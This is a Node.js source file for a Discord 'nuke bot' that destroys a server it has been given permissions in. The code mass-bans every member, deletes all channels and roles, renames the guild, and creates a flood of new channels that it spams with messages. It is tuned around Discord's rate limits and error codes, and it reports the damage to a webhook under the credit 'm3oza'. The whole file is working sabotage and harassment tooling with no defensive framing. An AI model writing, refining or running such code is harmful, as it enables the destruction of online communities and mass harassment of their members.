// language: JavaScript, file: nuke.js, runtime: Node.js 18+, target: Discord API v10
// Fixed engine: smart two-phase nuke, background spam, retry on error codes,
// rate-limit-aware channel creation (2 concurrent), stable on Wispbyte 512MB.

const { ChannelType, PermissionsBitField } = require('discord.js');

const sleep = ms => new Promise(r => setTimeout(r, ms));

// Concurrency limiter — N workers in parallel, stable RAM
async function withConcurrency(items, fn, limit) {
    let idx = 0;
    async function worker() {
        while (idx < items.length) {
            const item = items[idx++];
            try { await fn(item); } catch { /* skip */ }
        }
    }
    await Promise.all(Array.from({ length: Math.min(limit, items.length) }, worker));
}

// ── ops ───────────────────────────────────────────────────────────────────────

async function massban(guild) {
    let members;
    try { members = await guild.members.fetch(); } catch { return 0; }
    const targets = [...members.values()].filter(m => m.id !== guild.client.user.id);
    let count = 0;
    await withConcurrency(targets, async m => {
        await m.ban({ reason: 'nuke — credit: m3oza' });
        count++;
    }, 10);
    return count;
}

async function deleteAllChannels(guild) {
    const channels = [...guild.channels.cache.values()];
    let count = 0;
    await withConcurrency(channels, async ch => {
        await ch.delete();
        count++;
    }, 8);
    return count;
}

async function deleteAllRoles(guild) {
    const myHighest = guild.members.me?.roles?.highest?.position ?? 999;
    const roles = [...guild.roles.cache.values()].filter(r =>
        r.name !== '@everyone' && !r.managed && r.position < myHighest
    );
    await withConcurrency(roles, r => r.delete(), 8);
}

// Spam one channel in background — does not block channel creation loop
async function spamChannel(ch, message, pings) {
    const slots = Array.from({ length: pings });
    await withConcurrency(slots, () => ch.send(message).catch(() => {}), 2);
}

// Create channels and spam each immediately in background.
// Concurrency=2 matches Discord's sustained creation rate limit per guild.
// Retries on transient failures, exits early on hard cap (code 30013).
async function createAndSpam(guild, channelName, channelCount, spamMessage, pings) {
    // Refresh cache for accurate slot count
    try { await guild.channels.fetch(); } catch {}
    const current = guild.channels.cache.size;
    const actual  = Math.min(channelCount, Math.max(0, 500 - current));
    if (actual === 0) return { created: 0, messages: 0 };

    let created  = 0;
    let messages = 0;
    const spamTasks = [];
    const slots = Array.from({ length: actual });

    await withConcurrency(slots, async () => {
        let ch = null;
        for (let attempt = 0; attempt < 3; attempt++) {
            try {
                ch = await guild.channels.create({ name: channelName, type: ChannelType.GuildText });
                created++;
                break;
            } catch (e) {
                if (e.code === 30013) return;             // Discord: max channels reached — stop retrying
                if (e.code === 50013) return;             // Missing permissions
                if (attempt < 2) await sleep(800 * (attempt + 1)); // backoff: 800ms, 1600ms
            }
        }
        if (!ch) return;

        // Fire spam as background — don't block channel creation loop
        spamTasks.push(
            spamChannel(ch, spamMessage, pings).then(() => { messages += pings; })
        );
    }, 2); // 2 concurrent — matches Discord's rate limit

    // Wait for all background spam to complete
    await Promise.allSettled(spamTasks);
    return { created, messages };
}

// Standalone spam for /spam command
async function spamAll(channels, message, pings) {
    await withConcurrency(channels, ch => spamChannel(ch, message, pings), 5);
}

// ── master nuke — smart two-phase ────────────────────────────────────────────
// Phase 1: destruction in parallel (ban + delete channels + delete roles + rename)
// Phase 2: create + spam (after phase 1 so we know exact slot headroom)
// Permission-aware — checks bot's own perms before each op.
async function nuke(guild, config) {
    const me    = guild.members.me || await guild.members.fetchMe().catch(() => null);
    const perms = me?.permissions ?? new PermissionsBitField(0n);
    const admin = perms.has(PermissionsBitField.Flags.Administrator);
    const can   = f => admin || perms.has(PermissionsBitField.Flags[f]);

    const report = { banned: 0, channelsDeleted: 0, channelsCreated: 0, messages: 0 };

    // ── Phase 1: parallel destruction ────────────────────────────────────────
    const p1 = [];

    if (config.banAll     && can('BanMembers'))    p1.push(massban(guild).then(n => { report.banned = n; }));
    if (config.delRoles   && can('ManageRoles'))   p1.push(deleteAllRoles(guild));
    if (config.serverName && can('ManageGuild'))   p1.push(guild.setName(config.serverName).catch(() => {}));
    // Channel deletion runs in phase 1 so phase 2 knows exact headroom
    if (config.delChannels && can('ManageChannels'))
        p1.push(deleteAllChannels(guild).then(n => { report.channelsDeleted = n; }));

    await Promise.all(p1);

    // ── Phase 2: create + spam (now that deletions freed up slots) ────────────
    if (can('ManageChannels')) {
        const result = await createAndSpam(
            guild,
            config.channelName,
            config.channelCount,
            config.spamMessage,
            config.pingsPerChannel
        );
        report.channelsCreated = result.created;
        report.messages        = result.messages;
    }

    return report;
}

// Post nuke report to webhook (Node 18+ native fetch)
async function sendNukeLog(webhookUrl, guildName, report) {
    if (!webhookUrl) return;
    try {
        await fetch(webhookUrl, {
            method:  'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                username:   'Nuke Log',
                embeds: [{
                    title:       `Nuked: ${guildName}`,
                    description: [
                        `**Members banned:** ${report.banned}`,
                        `**Channels deleted:** ${report.channelsDeleted}`,
                        `**Channels created:** ${report.channelsCreated}`,
                        `**Messages sent:** ${report.messages}`,
                    ].join('\n'),
                    color:     0xff0000,
                    timestamp: new Date().toISOString(),
                    footer:    { text: 'credit: m3oza | Nuke Bot' },
                }],
            }),
        });
    } catch { /* webhook failure is non-fatal */ }
}

module.exports = { nuke, massban, deleteAllChannels, deleteAllRoles, createAndSpam, spamAll, sendNukeLog };
